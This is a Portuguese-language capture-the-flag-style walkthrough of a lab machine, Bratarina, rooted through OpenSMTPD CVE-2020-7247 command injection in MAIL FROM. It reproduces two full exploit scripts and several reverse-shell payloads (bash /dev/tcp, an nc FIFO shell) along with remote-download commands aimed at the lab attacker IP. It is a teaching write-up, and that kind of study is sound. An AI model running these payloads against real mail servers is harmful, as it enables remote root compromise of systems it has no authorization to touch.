---
tags: [offsec, pg-practice, walkthrough, opensmtpd, smtp, cve-2020-7247, rce, root]
alvo: 192.168.135.71
servico: OpenSMTPD 6.6.1p1 (TCP/25)
cve: CVE-2020-7247
nivel: iniciante-intermediario
status: comprometido (root)
data: 2026-07-13
---

# Walkthrough Didático — Bratarina / OpenSMTPD (CVE-2020-7247)

> 🎯 **Objetivo:** registrar, em ordem cronológica e com saídas reais, como o host `192.168.135.71` foi enumerado e comprometido diretamente como `root` por uma injeção no comando SMTP `MAIL FROM`.

> 📌 **Correção do enunciado:** o laboratório menciona OpenSMTPD `6.6.2` como vulnerável. No alvo, o próprio binário retornou `OpenSMTPD 6.6.1p1`. A faixa vulnerável é anterior a `6.6.2`; portanto, `6.6.2` é a versão que corrigiu esta falha.

## Como usar este documento

Cada fase mostra o comando realmente executado, como ele foi montado, a saída obtida e a decisão tomada. As falhas foram preservadas porque ensinam as restrições reais da CVE e evitam a falsa impressão de que todo payload funciona na primeira tentativa.

## Índice

- [Pré-requisitos](#pré-requisitos)
- [Como pensar](#como-pensar)
- [Fase 1 — Rede e alcance](#fase-1--rede-e-alcance)
- [Fase 2 — Descoberta de portas](#fase-2--descoberta-de-portas)
- [Fase 3 — Enumeração do SMTP](#fase-3--enumeração-do-smtp)
- [Fase 4 — Enumeração auxiliar de HTTP e SMB](#fase-4--enumeração-auxiliar-de-http-e-smb)
- [Fase 5 — Pesquisa da vulnerabilidade](#fase-5--pesquisa-da-vulnerabilidade)
- [Fase 6 — Testes e troubleshooting](#fase-6--testes-e-troubleshooting)
- [Fase 7 — Pesquisa de PoCs no GitHub](#fase-7--pesquisa-de-pocs-no-github)
- [Fase 8 — Exploração funcional com Metasploit](#fase-8--exploração-funcional-com-metasploit)
- [Fase 9 — Validação de root e captura da prova](#fase-9--validação-de-root-e-captura-da-prova)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Cadeia de exploração](#cadeia-de-exploração)
- [Checklist final](#checklist-final--o-que-um-humano-deveria-sempre-observar)
- [Glossário](#glossário)
- [Referências](#referências)
- [Auditoria do documento](#auditoria-do-documento)

## Pré-requisitos

| Item | Valor/versão usada | Finalidade |
|---|---|---|
| Alvo autorizado | `192.168.135.71` | Máquina Bratarina do laboratório |
| IP do atacante | `192.168.45.205` (`tun0`) | Receber callbacks pela VPN |
| Nmap | `7.99` | Descoberta e fingerprint de serviços |
| curl | instalado no atacante | Inspeção HTTP e consulta à API do GitHub |
| smbclient | instalado no atacante | Enumeração do compartilhamento SMB |
| Searchsploit | base local do Exploit-DB | Localizar PoCs conhecidos |
| Python 3 | instalado no atacante | Executar e adaptar PoCs SMTP |
| tcpdump | instalado no atacante | Confirmar o callback ICMP |
| Metasploit Framework | instalado no atacante | Fazer o framing SMTP e gerenciar o handler |
| Porta local TCP/80 | livre durante a exploração final | Receber o reverse shell |

## Como pensar

```text
Alvo alcançável
      |
      v
TCP/25 anuncia OpenSMTPD
      |
      v
MAIL FROM aceita ;comando; sem domínio
      |
      +--> comando ping gera três pacotes: RCE cega confirmada
      |
      v
Campo local limitado a 64 caracteres e metacaracteres filtrados
      |
      v
MAIL FROM curto consome cabeçalhos + corpo do e-mail vira script
      |
      v
Reverse shell para 192.168.45.205:80
      |
      v
uid=0(root) ⇒ /root/proof.txt
```

### Conceito da vulnerabilidade do zero

SMTP usa comandos textuais. Um cliente declara o remetente com `MAIL FROM:<endereco>`. O OpenSMTPD precisa validar esse endereço antes de inseri-lo no comando do MDA, o componente que grava a mensagem na caixa postal local.

Na versão vulnerável, `smtp_mailaddr()` rejeitava corretamente um *local part* inválido, mas retornava sucesso quando o domínio estava vazio. Assim, caracteres como espaço e `;` chegavam ao `/bin/sh -c` usado para chamar o MDA. O ponto e vírgula funciona como uma cerca com um portão quebrado: ele encerra o argumento esperado e abre espaço para um novo comando do atacante.

O campo possui duas limitações: o *local part* deve ter no máximo 64 caracteres e alguns metacaracteres, como `|`, são transformados. A técnica completa injeta apenas um laço curto que descarta cabeçalhos e chama `sh`; o payload maior fica no corpo da mensagem, que chega pela entrada padrão do MDA.

## Fase 1 — Rede e alcance

### O que fazer

**Objetivo:** identificar a interface da VPN, a rota usada para o alvo e confirmar conectividade básica antes de interpretar qualquer timeout como serviço filtrado.

```bash
ip -br addr
ip route
ping -c 2 -W 2 192.168.135.71
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `ip -br addr` | Exibe interfaces e endereços de forma resumida | Revelou `192.168.45.205` na `tun0` |
| `ip route` | Exibe a tabela de rotas | Confirmou que `192.168.135.0/24` usa a VPN |
| `ping` | Envia ICMP Echo Request | Valida alcance de camada de rede |
| `-c 2` | Envia dois pacotes | Evidência suficiente sem tráfego desnecessário |
| `-W 2` | Aguarda até dois segundos por resposta | Evita espera indefinida em caso de perda |

### Saída obtida

```text
tun0             UNKNOWN        192.168.45.205/24 fe80::c6da:2e45:1dc2:94f7/64
192.168.135.0/24 via 192.168.45.254 dev tun0
64 bytes from 192.168.135.71: icmp_seq=1 ttl=61 time=276 ms
64 bytes from 192.168.135.71: icmp_seq=2 ttl=61 time=300 ms

2 packets transmitted, 2 received, 0% packet loss
```

### O que observar

- O callback precisa usar `192.168.45.205`, não o IP da Wi-Fi.
- TTL `61` e latência alta são compatíveis com um alvo atravessado pela VPN.

### Por quê / Decisão

**Hipótese:** a rota do lab estava funcional. O comando e a saída acima mostraram respostas ICMP e a rota por `tun0`. Com base nisso, o próximo passo foi enumerar todas as portas TCP.

## Fase 2 — Descoberta de portas

### O que fazer

**Objetivo:** usar o Nmap para mapear a superfície TCP completa antes de concentrar o estudo no SMTP.

```bash
nmap -Pn -sS -p- --min-rate 3000 --max-retries 2 -oA /root/opensmtpd-allports 192.168.135.71
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-Pn` | Assume o host ativo | Evita depender de descoberta ICMP |
| `-sS` | Faz SYN scan | Descoberta TCP rápida e padrão em Linux |
| `-p-` | Testa as 65.535 portas TCP | Impede perder serviços fora das portas comuns |
| `--min-rate 3000` | Solicita pelo menos 3.000 pacotes/s | Reduz o tempo no ambiente de lab |
| `--max-retries 2` | Limita retransmissões | Evita prolongar demais o scan em portas filtradas |
| `-oA /root/opensmtpd-allports` | Salva formatos normal, grepable e XML | Preserva evidência para consulta posterior |
| `192.168.135.71` | Host alvo | IP fornecido pelo laboratório |

### Saída obtida

```text
Nmap scan report for 192.168.135.71
Host is up (0.15s latency).
Not shown: 65530 filtered tcp ports (no-response)
PORT    STATE  SERVICE
22/tcp  open   ssh
25/tcp  open   smtp
53/tcp  closed domain
80/tcp  open   http
445/tcp open   microsoft-ds

Nmap done: 1 IP address (1 host up) scanned in 44.53 seconds
```

### O que observar

O resultado expôs quatro entradas reais: SSH, SMTP, HTTP e SMB. A porta 53 apareceu fechada, portanto não é uma superfície ativa.

### Por quê / Decisão

**Hipótese:** TCP/25 poderia confirmar o produto indicado no enunciado. Como o scan mostrou a porta aberta, foi executada detecção detalhada nela e no SSH.

## Fase 3 — Enumeração do SMTP

### O que fazer

**Objetivo:** identificar produto, comandos SMTP e a possibilidade de relay usando detecção de versão e scripts NSE.

```bash
nmap -Pn -sCV -p 22,25 --script=banner,smtp-commands,smtp-open-relay -oA /root/opensmtpd-services 192.168.135.71
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-sC` | Executa scripts NSE padrão | Enriquece a enumeração sem exploração destrutiva |
| `-sV` | Detecta produto e versão | Distingue OpenSMTPD de Postfix, Exim e Sendmail |
| `-p 22,25` | Limita o scan às portas descobertas | Usa valores derivados da Fase 2 |
| `--script=banner,smtp-commands,smtp-open-relay` | Executa scripts SMTP específicos | Coleta banner, capacidades e testa relay aberto |
| `-oA /root/opensmtpd-services` | Salva a evidência em três formatos | Permite auditoria posterior |

### Saída obtida

```text
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
25/tcp open  smtp    OpenSMTPD
|_smtp-open-relay: Server doesn't seem to be an open relay, all tests failed
| smtp-commands: bratarina Hello nmap.scanme.org [192.168.45.205], pleased to meet you,
|   8BITMIME, ENHANCEDSTATUSCODES, SIZE 36700160, DSN, HELP
|_banner: 220 bratarina ESMTP OpenSMTPD
Service Info: Host: bratarina; OS: Linux
```

### O que observar

- `220 bratarina ESMTP OpenSMTPD` confirma produto e hostname.
- O banner não revela a versão real.
- Relay fechado não impede CVE-2020-7247; a falha está no processamento de remetentes destinados a usuários locais.

### Por quê / Decisão

**Hipótese:** o produto era OpenSMTPD, mas a versão permanecia desconhecida. A confirmação do produto justificou pesquisar exploits e, paralelamente, verificar se HTTP/SMB continham pistas auxiliares.

## Fase 4 — Enumeração auxiliar de HTTP e SMB

### HTTP

**Objetivo:** usar o curl para observar cabeçalhos e tecnologia web sem depender do navegador.

```bash
curl -i --max-time 10 http://192.168.135.71/
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-i` | Inclui os cabeçalhos HTTP na saída | Permite fingerprint de servidor e framework |
| `--max-time 10` | Limita toda a requisição a dez segundos | Evita travar a enumeração |
| URL | Faz GET na raiz da porta 80 | Porta encontrada na Fase 2 |

### Saída obtida

```text
HTTP/1.1 404 NOT FOUND
Server: nginx/1.14.0 (Ubuntu)
Content-Type: text/html; charset=utf-8
Content-Length: 6461
Set-Cookie: session=VALOR_DE_SESSAO; HttpOnly; Path=/

<title>Page not found - FlaskBB</title>
<div class="flaskbb-title">FlaskBB</div>
```

> (saída truncada — a real é maior; foram preservados os cabeçalhos e elementos de fingerprint relevantes.)

### SMB

**Objetivo:** usar o smbclient para verificar acesso anônimo e listar compartilhamentos SMB.

```bash
smbclient -N -L //192.168.135.71
smbclient -N //192.168.135.71/backups -c 'ls; recurse ON; prompt OFF; mget *'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-N` | Não solicita senha | Testa sessão nula/anônima |
| `-L` | Lista os compartilhamentos | Descobre nomes antes de acessar |
| `//192.168.135.71/backups` | Abre o share encontrado | Usa o nome revelado pelo primeiro comando |
| `-c` | Executa uma sequência de comandos SMB | Lista e baixa arquivos sem sessão interativa |
| `recurse ON` | Ativa recursão | Inclui subdiretórios, se existirem |
| `prompt OFF` | Remove confirmação por arquivo | Automatiza `mget` |
| `mget *` | Baixa todos os arquivos visíveis | Preserva o artefato exposto |

### Saída obtida

```text
Anonymous login successful

Sharename       Type      Comment
---------       ----      -------
backups         Disk      Share for backups
IPC$            IPC       IPC Service (Samba 4.7.6-Ubuntu)

getting file \passwd.bak of size 1747 as passwd.bak
```

O arquivo foi revelado pelo `ls/mget`; somente depois foi lido localmente:

```bash
sed -n '1,220p' /root/passwd.bak
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `sed` | Processa texto por linhas | Exibe o artefato sem modificá-lo |
| `-n` | Suprime impressão automática | Mostra apenas o intervalo solicitado |
| `'1,220p'` | Imprime linhas 1 a 220 | O arquivo possui menos linhas e foi exibido por completo |
| `/root/passwd.bak` | Arquivo baixado pelo comando anterior | Caminho conhecido pela saída do `mget` |

### Saída obtida

```text
root:x:0:0:root:/root:/bin/bash
neil:x:1000:1000:neil,,,:/home/neil:/bin/bash
_smtpd:x:1001:1001:SMTP Daemon:/var/empty:/sbin/nologin
_smtpq:x:1002:1002:SMTPD Queue:/var/empty:/sbin/nologin
postgres:x:111:116:PostgreSQL administrator,,,:/var/lib/postgresql:/bin/bash
```

> (saída truncada — a real é maior; foram mantidas as contas relevantes.)

### O que observar

O SMB expôs informação de contas, especialmente `neil` e as contas do OpenSMTPD, mas nenhuma senha ou hash. Como a porta 25 já apresentava um vetor direto previsto no lab, a enumeração retornou ao SMTP.

## Fase 5 — Pesquisa da vulnerabilidade

### O que fazer

**Objetivo:** consultar a base offline do Exploit-DB pelo produto identificado e inspecionar a implementação antes de executá-la.

```bash
searchsploit OpenSMTPD
searchsploit -p 47984
sed -n '1,240p' /usr/share/exploitdb/exploits/linux/remote/47984.py
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `searchsploit OpenSMTPD` | Busca exploits locais pelo produto | O Nmap confirmou esse nome na Fase 3 |
| `-p 47984` | Mostra o caminho absoluto do EDB-ID | Permite localizar o PoC sem adivinhar diretórios |
| `sed -n '1,240p'` | Exibe o código do PoC | Revisão obrigatória antes da execução |

### Saída obtida

```text
OpenSMTPD 6.6.1 - Remote Code Execution                        | linux/remote/47984.py

Exploit: OpenSMTPD 6.6.1 - Remote Code Execution
URL: https://www.exploit-db.com/exploits/47984
Path: /usr/share/exploitdb/exploits/linux/remote/47984.py
Codes: CVE-2020-7247
Verified: True
```

### Conteúdo integral do PoC executado

```python
from socket import *
import sys

if len(sys.argv) != 4:
    print('Usage {} <target ip> <target port> <command>'.format(sys.argv[0]))
    sys.exit(1)

ADDR = sys.argv[1]
PORT = int(sys.argv[2])
CMD = sys.argv[3]

s = socket(AF_INET, SOCK_STREAM)
s.connect((ADDR, PORT))

res = s.recv(1024)
if 'OpenSMTPD' not in str(res):
    print('[!] No OpenSMTPD detected')
    sys.exit(1)

print('[*] OpenSMTPD detected')
s.send(b'HELO x\r\n')
res = s.recv(1024)
if '250' not in str(res):
    print('[!] Error connecting, expected 250')
    sys.exit(1)

print('[*] Connected, sending payload')
s.send(bytes('MAIL FROM:<;{};>\r\n'.format(CMD), 'utf-8'))
res = s.recv(1024)
if '250' not in str(res):
    print('[!] Error sending payload, expected 250')
    print('[!] Received: {}'.format(str(res)))
    sys.exit(1)

print('[*] Payload sent')
s.send(b'RCPT TO:<root>\r\n')
s.recv(1024)
s.send(b'DATA\r\n')
s.recv(1024)
s.send(b'\r\nxxx\r\n.\r\n')
s.recv(1024)
s.send(b'QUIT\r\n')
s.recv(1024)
print('[*] Done')
```

### O que observar

O script transforma o terceiro argumento em `MAIL FROM:<;COMANDO;>`, envia a mensagem a `root` e conclui a entrega. O comando entra no *local part* do remetente e alcança o shell que monta o MDA.

### Por quê / Decisão

**Hipótese:** o servidor aceitaria um remetente inválido com `;`. O PoC mostrava exatamente esse mecanismo e indicava a faixa `< 6.6.2`. O passo seguinte foi testar um reverse shell direto e observar a resposta SMTP.

Referência Exploit-DB: https://www.exploit-db.com/exploits/47984

## Fase 6 — Testes e troubleshooting

### 6.1 Payload direto rejeitado

```bash
python3 /usr/share/exploitdb/exploits/linux/remote/47984.py 192.168.135.71 25 "bash -c 'bash -i >& /dev/tcp/192.168.45.205/4444 0>&1'"
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `python3` | Executa o PoC revisado | O arquivo usa sintaxe Python 3 |
| Caminho do PoC | Implementa a conversa SMTP | Foi obtido com `searchsploit -p 47984` |
| `192.168.135.71` | Endereço SMTP alvo | Host autorizado |
| `25` | Porta SMTP | Descoberta pelo Nmap |
| Comando Bash | Solicita shell interativo via TCP/4444 | Teste inicial de callback |

### Saída obtida

```text
[*] OpenSMTPD detected
[*] Connected, sending payload
[!] Error sending payload, expected 250
[!] Received: b'503 5.5.4 Invalid command arguments: Unsupported option &\r\n'
```

### O que observar

O servidor não rejeitou a estrutura `;comando;`; rejeitou especificamente `&`. Isso mostra que a injeção existe, mas o campo possui filtro de metacaracteres.

### 6.2 Dois estágios aceitos, mas sem download

Foi iniciado um servidor HTTP local com um payload Bash e foram testados `wget` e `curl` no alvo. Os comandos SMTP receberam `250`, mas não houve requisição HTTP no servidor local.

```bash
python3 -m http.server 8888 --bind 192.168.45.205
python3 /usr/share/exploitdb/exploits/linux/remote/47984.py 192.168.135.71 25 'wget 192.168.45.205:8888/x -O /tmp/x'
python3 /usr/share/exploitdb/exploits/linux/remote/47984.py 192.168.135.71 25 'curl 192.168.45.205:8888/x -o /tmp/x'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `python3 -m http.server` | Serve arquivos por HTTP | Tentativa de mover o payload para fora do campo limitado |
| `8888` | Porta do servidor local | A porta 8000 já estava ocupada |
| `--bind 192.168.45.205` | Escuta somente no IP da VPN | Garante a interface correta |
| `wget` com `-O /tmp/x` | Tentaria baixar e salvar o payload | Primeiro utilitário de transferência testado |
| `curl` com `-o /tmp/x` | Segunda forma de download | Alternativa caso `wget` não existisse |

### Saída obtida

```text
[*] OpenSMTPD detected
[*] Connected, sending payload
[*] Payload sent
[*] Done
```

Não houve log de requisição no servidor HTTP nem callback de shell.

### 6.3 Prova controlada de RCE cega

**Objetivo:** usar o tcpdump para verificar na interface VPN se um comando simples realmente sai do alvo, separando “RCE falhou” de “payload/transferência falhou”.

```bash
tcpdump -ni tun0 'host 192.168.135.71 and (icmp or tcp port 8888 or tcp port 4444)'
python3 /usr/share/exploitdb/exploits/linux/remote/47984.py 192.168.135.71 25 'ping -c 3 192.168.45.205'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `tcpdump` | Captura pacotes | Fornece evidência fora de banda da execução |
| `-n` | Não resolve nomes | Mantém a saída rápida e objetiva |
| `-i tun0` | Captura na VPN | Interface confirmada na Fase 1 |
| Filtro BPF | Restringe ao alvo e callbacks relevantes | Reduz ruído |
| `ping -c 3` | Solicita três ICMP Echo Requests | Comando curto, sem metacaracteres filtrados |

### Saída obtida

```text
[*] OpenSMTPD detected
[*] Connected, sending payload
[*] Payload sent
[*] Done

11:27:35.759804 IP 192.168.135.71 > 192.168.45.205: ICMP echo request, id 2170, seq 1, length 64
11:27:36.830881 IP 192.168.135.71 > 192.168.45.205: ICMP echo request, id 2170, seq 2, length 64
11:27:37.854519 IP 192.168.135.71 > 192.168.45.205: ICMP echo request, id 2170, seq 3, length 64
```

### Por quê / Decisão

**Hipótese:** a CVE funcionava, mas os utilitários/payloads anteriores não produziam o callback. O comando e a captura mostraram três pacotes originados em `192.168.135.71`. Com base nessa evidência, a RCE cega foi considerada confirmada e a investigação passou ao método de executar o corpo do e-mail.

### 6.4 Por que o corpo do e-mail resolve a limitação

O remetente curto usa uma construção como:

```text
;for t in F k q b M 6 t x G V l q i s;do read t;done;sh;exit 0;
```

O laço faz 14 leituras, descartando os cabeçalhos automáticos. Em seguida, `sh` continua lendo a entrada padrão. O corpo começa com 14 linhas `#`, que funcionam como uma “zona de pouso”: mesmo que a contagem varie ligeiramente, comentários são inofensivos. Depois deles vem o reverse shell completo, onde `|`, `>`, `<` e `&` são permitidos porque já não estão no endereço SMTP.

Referência técnica da Qualys/oss-sec: https://seclists.org/oss-sec/2020/q1/40

## Fase 7 — Pesquisa de PoCs no GitHub

### O que fazer

**Objetivo:** consultar a API do GitHub e comparar PoCs públicos com o comportamento observado, sem executar código opaco.

```bash
curl -sS --max-time 20 -H 'Accept: application/vnd.github+json' 'https://api.github.com/search/repositories?q=CVE-2020-7247&per_page=20' | jq -r '.items[] | [.full_name,.stargazers_count,.updated_at,.html_url,.description] | @tsv'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `curl -sS` | Consulta HTTP sem barra de progresso, mas mostra erros | Mantém a evidência limpa |
| `--max-time 20` | Limita a consulta | Evita bloqueio por rede/API |
| `-H Accept` | Solicita JSON da API GitHub | Formato apropriado para `jq` |
| Endpoint `search/repositories` | Pesquisa pelo CVE | Usa identificador inequívoco |
| `per_page=20` | Retorna até vinte itens | Amostra suficiente |
| `jq -r` | Extrai campos relevantes em texto | Facilita comparar repositórios |

### Saída obtida

```text
FiroSolutions/cve-2020-7247-exploit  25  2024-08-12  https://github.com/FiroSolutions/cve-2020-7247-exploit  Python exploit of cve-2020-7247
superzerosec/cve-2020-7247            4  2024-08-12  https://github.com/superzerosec/cve-2020-7247            OpenSMTPD version 6.6.2 remote code execution exploit
QTranspose/CVE-2020-7247-exploit     11  2024-06-27  https://github.com/QTranspose/CVE-2020-7247-exploit     OpenSMTPD 6.4.0 - 6.6.1 Remote Code Execution PoC exploit
r0lh/CVE-2020-7247                    5  2025-08-12  https://github.com/r0lh/CVE-2020-7247                    Proof Of Concept Exploit for OpenSMTPD < 6.6.2
```

### Análise dos candidatos

| Repositório | Técnica | Avaliação |
|---|---|---|
| https://github.com/FiroSolutions/cve-2020-7247-exploit | Executa `echo` pelo corpo para gravar arquivo | Útil para validar escrita, não entrega shell por si só |
| https://github.com/superzerosec/cve-2020-7247 | Corpo do e-mail + FIFO + `nc` | Depende de pwntools local e `nc` remoto |
| https://github.com/QTranspose/CVE-2020-7247-exploit | 15 comentários + reverse shell Bash | Melhor correspondência conceitual; código pequeno e legível |
| https://github.com/r0lh/CVE-2020-7247 | Implementação Go + FIFO + `nc` | Depende de Go local e `nc` remoto |

O PoC QTranspose foi testado diretamente por pipeline, mas parou antes de abrir conexão porque o módulo local `pwn` não estava instalado:

```bash
curl -sS --max-time 20 https://raw.githubusercontent.com/QTranspose/CVE-2020-7247-exploit/main/exploit.py | python3 - 192.168.135.71 25 192.168.45.205 80 root
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| URL `raw.githubusercontent.com` | Baixa o código inspecionado | Evita clonar um repositório inteiro |
| Pipe para `python3 -` | Executa o texto recebido pela entrada padrão | Mantém o teste pontual |
| Argumentos | Informam alvo, porta SMTP, callback, porta 80 e destinatário root | Valores reais da sessão |

### Saída obtida

```text
Traceback (most recent call last):
  File "<stdin>", line 3, in <module>
ModuleNotFoundError: No module named 'pwn'
```

### Conteúdo integral do PoC QTranspose testado

```python
#!/usr/bin/python3
from pwn import *
import sys

try:
    target_host = sys.argv[1]
    target_port = int(sys.argv[2])
    rev_host = sys.argv[3]
    rev_port = int(sys.argv[4])
    email = sys.argv[5]
except:
    log.failure("Usage: python3 exploit.py <target_host> <target_port> <reverse_host> <reverse_port> <recipient_email>")
    exit()

r = remote(target_host, target_port)
banner = r.recvline().decode()
if "OpenSMTPD" in banner:
    log.success("Target port is running OpenSMTPD")
    p = log.progress(f"Sending love letter to {email}")
    r.sendline("HELO lol.com")
    res = r.recvline().decode()
    p.status(res)
    r.sendline("MAIL FROM:<;for d in x t J z 5 o N G K 9 3 B 1 n Y;do read d;done;bash;exit 0;>")
    res = r.recvline().decode()
    p.status(res)
    if "250" not in res:
        log.failure("Target not vulnerable!")
        r.close()
        exit()
    r.sendline(f"RCPT TO:<{email}>")
    res = r.recvline().decode()
    p.status(res)
    if "250" not in res:
        log.failure("Recipient email address is invalid!")
        r.close()
        exit()
    r.sendline("DATA")
    res = r.recvline().decode()
    p.status(res)
    payload = f"""
#
#
#
#
#
#
#
#
#
#
#
#
#
#
#
bash -c 'bash -i >& /dev/tcp/{rev_host}/{rev_port} 0>&1'
.
"""
    r.send(payload)
    p.success("Done")
    r.close()
    l = listen(rev_port, bindaddr=rev_host)
    l.wait_for_connection()
    l.interactive()
else:
    log.failure("Target port is not running OpenSMTPD!")
    r.close()
```

### Por quê / Decisão

**Hipótese:** uma implementação madura da mesma técnica cuidaria corretamente do framing SMTP. O PoC do GitHub confirmou a construção do corpo, mas a dependência ausente interrompeu o teste. Como o Metasploit já estava instalado e seu módulo usa a mesma técnica auditada, ele foi escolhido sem instalar dependências novas.

## Fase 8 — Exploração funcional com Metasploit

### O que fazer

**Objetivo:** usar o módulo especializado do Metasploit para sincronizar a sessão SMTP, montar o corpo com a “comment slide” e iniciar o handler antes da entrega.

```bash
msfconsole -q -x 'use exploit/unix/smtp/opensmtpd_mail_from_rce; set RHOSTS 192.168.135.71; set RPORT 25; set LHOST 192.168.45.205; set LPORT 80; set ForceExploit true; run'
```

| Parâmetro/comando | O que faz | Por que usamos aqui |
|---|---|---|
| `msfconsole` | Abre o Metasploit Framework | O módulo SMTP e o handler já estavam disponíveis |
| `-q` | Oculta o banner | Mantém a evidência mais limpa |
| `-x` | Executa comandos ao iniciar | Torna a configuração reproduzível |
| `use exploit/unix/smtp/opensmtpd_mail_from_rce` | Seleciona CVE-2020-7247 | Módulo específico para `MAIL FROM` |
| `RHOSTS 192.168.135.71` | Define o alvo | IP autorizado |
| `RPORT 25` | Define SMTP | Porta descoberta na Fase 2 |
| `LHOST 192.168.45.205` | Define IP do callback | IP da VPN confirmado na Fase 1 |
| `LPORT 80` | Define porta do handler | Porta usada com sucesso; evita o callback 4444 que não apareceu nas tentativas anteriores |
| `ForceExploit true` | Prossegue apesar do check inconclusivo | O banner e o ping já provaram produto e RCE |
| `run` | Inicia handler e exploit | Executa a cadeia |

### Como o payload entra no SMTP

O módulo envia:

1. `MAIL FROM` com um laço curto de `read`, dentro do limite do remetente;
2. `RCPT TO:<root>`, selecionando entrega local;
3. `DATA` com 14 linhas de comentário;
> ⚠️ O próximo item é o payload efetivamente executado e altera temporariamente `/tmp`.

4. `mkfifo /tmp/ygujp; nc 192.168.45.205 80 0</tmp/ygujp | /bin/sh >/tmp/ygujp 2>&1; rm /tmp/ygujp`, agora no corpo, onde os metacaracteres são interpretados pelo shell;
5. um handler local em `192.168.45.205:80`.

### Saída obtida

> ⚠️ O bloco abaixo registra o payload efetivamente executado, incluindo a criação e `rm /tmp/ygujp` para a remoção do FIFO temporário. Em ambiente real, isso altera o alvo e exige autorização.

```text
[*] Started reverse TCP handler on 192.168.45.205:80
[!] 192.168.135.71:25 - The service is running, but could not be validated. OpenSMTPD detected
[*] 192.168.135.71:25 - Connecting to OpenSMTPD
[*] 192.168.135.71:25 - Saying hello and sending exploit
[*] 192.168.135.71:25 - Sending: MAIL FROM:<;for t in F k q b M 6 t x G V l q i s;do read t;done;sh;exit 0;>
[*] 192.168.135.71:25 - Sending: RCPT TO:<root>
[*] 192.168.135.71:25 - Sending: DATA
[*] 192.168.135.71:25 - Sending: mkfifo /tmp/ygujp; nc 192.168.45.205 80 0</tmp/ygujp | /bin/sh >/tmp/ygujp 2>&1; rm /tmp/ygujp
[*] Command shell session 1 opened (192.168.45.205:80 -> 192.168.135.71:34192)
```

### O que observar

- `check` inconclusivo não significa seguro; ele confirmou OpenSMTPD, mas não a versão.
- A mensagem `Command shell session 1 opened` é a evidência do callback TCP.
- O sentido `192.168.45.205:80 -> 192.168.135.71:34192` mostra que o alvo iniciou a conexão para o handler.

### Por quê / Decisão

**Hipótese:** o framing preciso do corpo faria a técnica funcionar. A saída mostrou o corpo enviado, a mensagem aceita e a sessão aberta. Com base nisso, a exploração remota foi considerada bem-sucedida e a próxima etapa foi verificar o contexto de privilégio.

## Fase 9 — Validação de root e captura da prova

### 9.1 Identidade e sistema

```bash
id
whoami
hostname
pwd
uname -a
ls -la /root
find /root -maxdepth 2 -type f -printf '%p\n' 2>/dev/null
```

| Comando/parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `id` | Mostra UID, GID e grupos | Prova objetiva do privilégio |
| `whoami` | Mostra o usuário efetivo | Confirmação legível |
| `hostname` | Mostra o nome da máquina | Correlaciona a sessão com `bratarina` |
| `pwd` | Mostra o diretório atual | Contextualiza a sessão |
| `uname -a` | Mostra kernel e arquitetura | Registra contexto do alvo |
| `ls -la /root` | Lista o diretório root | Revela o nome `proof.txt` antes de lê-lo |
| `find /root -maxdepth 2 -type f` | Enumera arquivos regulares | Confirma o caminho da prova |
| `-printf '%p\n'` | Imprime o caminho completo | Evita ambiguidade |
| `2>/dev/null` | Suprime erros | Mantém a evidência limpa |

### Saída obtida

```text
uid=0(root) gid=0(root) groups=0(root)
root
bratarina
/root
Linux bratarina 4.15.0-109-generic #110-Ubuntu SMP Tue Jun 23 02:39:32 UTC 2020 x86_64 GNU/Linux

-rw-r--r-- 1 root root 33 Jul 13 11:21 proof.txt
/root/proof.txt
```

### 9.2 Leitura da prova

O caminho foi revelado pelos comandos `ls` e `find` anteriores.

```bash
cat /root/proof.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `cat` | Imprime o conteúdo do arquivo | Captura a prova final descoberta anteriormente |
| `/root/proof.txt` | Caminho da prova | Foi revelado por `ls` e `find` |

### Saída obtida

```text
042bd8ee21a355aa2698b997a5f275ec
```

### 9.3 Confirmação da versão e configuração vulnerável

O processo revelou primeiro o caminho real do binário:

```bash
ps auxww | grep '[s]mtpd'
for p in $(pgrep smtpd); do echo PID=$p; readlink -f /proc/$p/exe; tr '\0' ' ' </proc/$p/cmdline; echo; done
```

| Comando/parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `ps auxww` | Lista processos com linhas completas | Localiza o daemon e seus argumentos |
| `grep '[s]mtpd'` | Filtra o nome sem capturar o próprio grep | Isola processos SMTP |
| `pgrep smtpd` | Obtém PIDs | Alimenta a inspeção de `/proc` |
| `readlink -f /proc/<PID>/exe` | Resolve o executável real | Revela `/usr/local/sbin/smtpd` |
| `tr '\0' ' '` | Converte separadores NUL da linha de comando | Torna `cmdline` legível |

### Saída obtida

```text
root 677 0.0 0.3 37084 6352 ? Ss 10:06 0:00 /usr/local/sbin/smtpd -d
_smtpd 698 0.0 0.2 36764 5896 ? S 10:06 0:00 smtpd: klondike
_smtpd 701 0.0 0.3 37180 6320 ? S 10:06 0:00 smtpd: pony express
_smtpq 702 0.0 0.3 37028 6308 ? S 10:06 0:00 smtpd: queue
/usr/local/sbin/smtpd
```

Com o caminho conhecido, foram consultados o help do binário e o arquivo de configuração descoberto em `/usr/local/etc`:

```bash
/usr/local/sbin/smtpd -h 2>&1 | head -20
strings /usr/local/sbin/smtpd | grep -E 'OpenSMTPD|6\.6\.' | head -20
find /usr/local/etc /etc -maxdepth 3 -type f -iname '*smtpd*' -o -iname 'smtpd.conf' 2>/dev/null
sed -n '1,160p' /usr/local/etc/smtpd.conf
```

| Comando/parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `smtpd -h` | Exibe ajuda e versão compilada | Fonte autoritativa local para a versão |
| `2>&1` | Une stderr e stdout | A ajuda foi escrita em stderr |
